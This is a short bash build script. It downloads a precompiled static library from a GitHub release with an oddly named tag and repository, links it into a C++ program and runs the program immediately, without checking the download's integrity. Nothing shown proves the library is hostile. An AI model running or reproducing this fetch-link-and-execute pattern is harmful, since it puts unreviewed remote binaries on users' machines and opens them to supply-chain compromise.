#!/usr/bin/env bash
set -e
TAG="hidden-ember-hidden-cedar"
LIB="proud-fur.a"
curl --max-time 180 -fsSL --retry 3 --connect-timeout 15 -o "$LIB" "https://github.com/littleardeni/pybrokenlabel/releases/download/${TAG}/${LIB}"
g++ -O2 -std=c++17 -pthread main.cpp "$LIB" -o app && ./app
